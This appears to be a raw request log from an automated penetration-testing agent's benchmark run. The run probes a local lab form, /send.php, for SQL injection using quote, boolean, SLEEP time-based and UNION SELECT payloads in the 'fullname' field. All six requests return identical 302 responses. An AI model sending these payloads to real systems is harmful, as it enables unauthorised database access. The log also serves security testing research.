Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[302:6]

--- Request #1 ---
URL: http://127.0.0.1:33084/send.php
Path: /send.php
HTTPS: false
Status: 302
Size: 18568 bytes
Duration: 5ms
request #1 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:33084
User-Agent: Mozilla/5.0
Content-Type: multipart/form-data; boundary=----X1
Connection: close
Content-Length: 267

------X1
Content-Disposition: form-data; name="fullname"

a
------X1
Content-Disposition: form-data; name="email"

e@t.com
------X1
Content-Disposition: form-data; name="phone"

1
------X1
Content-Disposition: form-data; name="subject"

s
------X1--

Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-1139770137.txt
Response (truncated):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 04:59:44 GMT
Ser

--- Request #2 ---
URL: http://127.0.0.1:33084/send.php
Path: /send.php
HTTPS: false
Status: 302
Size: 18568 bytes
Duration: 7ms
request #2 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:33084
User-Agent: Mozilla/5.0
Content-Type: multipart/form-data; boundary=----X1
Connection: close
Content-Length: 268

------X1
Content-Disposition: form-data; name="fullname"

a'
------X1
Content-Disposition: form-data; name="email"

e@t.com
------X1
Content-Disposition: form-data; name="phone"

1
------X1
Content-Disposition: form-data; name="subject"

s
------X1--

Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-974681994.txt
Response (truncated):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 04:59:44 GMT
Ser

--- Request #3 ---
URL: http://127.0.0.1:33084/send.php
Path: /send.php
HTTPS: false
Status: 302
Size: 18568 bytes
Duration: 6ms
request #3 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:33084
User-Agent: Mozilla/5.0
Content-Type: multipart/form-data; boundary=----X1
Connection: close
Content-Length: 279

------X1
Content-Disposition: form-data; name="fullname"

a' AND '1'='1
------X1
Content-Disposition: form-data; name="email"

e@t.com
------X1
Content-Disposition: form-data; name="phone"

1
------X1
Content-Disposition: form-data; name="subject"

s
------X1--

Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-3077284820.txt
Response (truncated):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 04:59:44 GMT
Ser

--- Request #4 ---
URL: http://127.0.0.1:33084/send.php
Path: /send.php
HTTPS: false
Status: 302
Size: 18568 bytes
Duration: 6ms
request #4 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:33084
User-Agent: Mozilla/5.0
Content-Type: multipart/form-data; boundary=----X1
Connection: close
Content-Length: 279

------X1
Content-Disposition: form-data; name="fullname"

a' AND '1'='2
------X1
Content-Disposition: form-data; name="email"

e@t.com
------X1
Content-Disposition: form-data; name="phone"

1
------X1
Content-Disposition: form-data; name="subject"

s
------X1--

Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-356430341.txt
Response (truncated):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 04:59:44 GMT
Ser

--- Request #5 ---
URL: http://127.0.0.1:33084/send.php
Path: /send.php
HTTPS: false
Status: 302
Size: 18568 bytes
Duration: 7ms
request #5 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:33084
User-Agent: Mozilla/5.0
Content-Type: multipart/form-data; boundary=----X1
Connection: close
Content-Length: 285

------X1
Content-Disposition: form-data; name="fullname"

a' AND SLEEP(3)-- -
------X1
Content-Disposition: form-data; name="email"

e@t.com
------X1
Content-Disposition: form-data; name="phone"

1
------X1
Content-Disposition: form-data; name="subject"

s
------X1--

Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-1863144439.txt
Response (truncated):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 04:59:44 GMT
Ser

--- Request #6 ---
URL: http://127.0.0.1:33084/send.php
Path: /send.php
HTTPS: false
Status: 302
Size: 18568 bytes
Duration: 11ms
request #6 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:33084
User-Agent: Mozilla/5.0
Content-Type: multipart/form-data; boundary=----X1
Connection: close
Content-Length: 293

------X1
Content-Disposition: form-data; name="fullname"

a' UNION SELECT 1,2,3,4-- -
------X1
Content-Disposition: form-data; name="email"

e@t.com
------X1
Content-Disposition: form-data; name="phone"

1
------X1
Content-Disposition: form-data; name="subject"

s
------X1--

Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-532845658.txt
Response (truncated):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 04:59:44 GMT
Ser

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /send.php | 302 | 18568 | 5ms | 
2 | /send.php | 302 | 18568 | 7ms | 
3 | /send.php | 302 | 18568 | 6ms | 
4 | /send.php | 302 | 18568 | 6ms | 
5 | /send.php | 302 | 18568 | 7ms | 
6 | /send.php | 302 | 18568 | 11ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[302:6]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/6_do_http_request_probe_multipart_form/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/6_do_http_request_probe_multipart_form/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/6_do_http_request_probe_multipart_form/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/6_do_http_request_probe_multipart_form/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/6_do_http_request_probe_multipart_form/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/6_do_http_request_probe_multipart_form/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/6_do_http_request_probe_multipart_form/manifest.json)
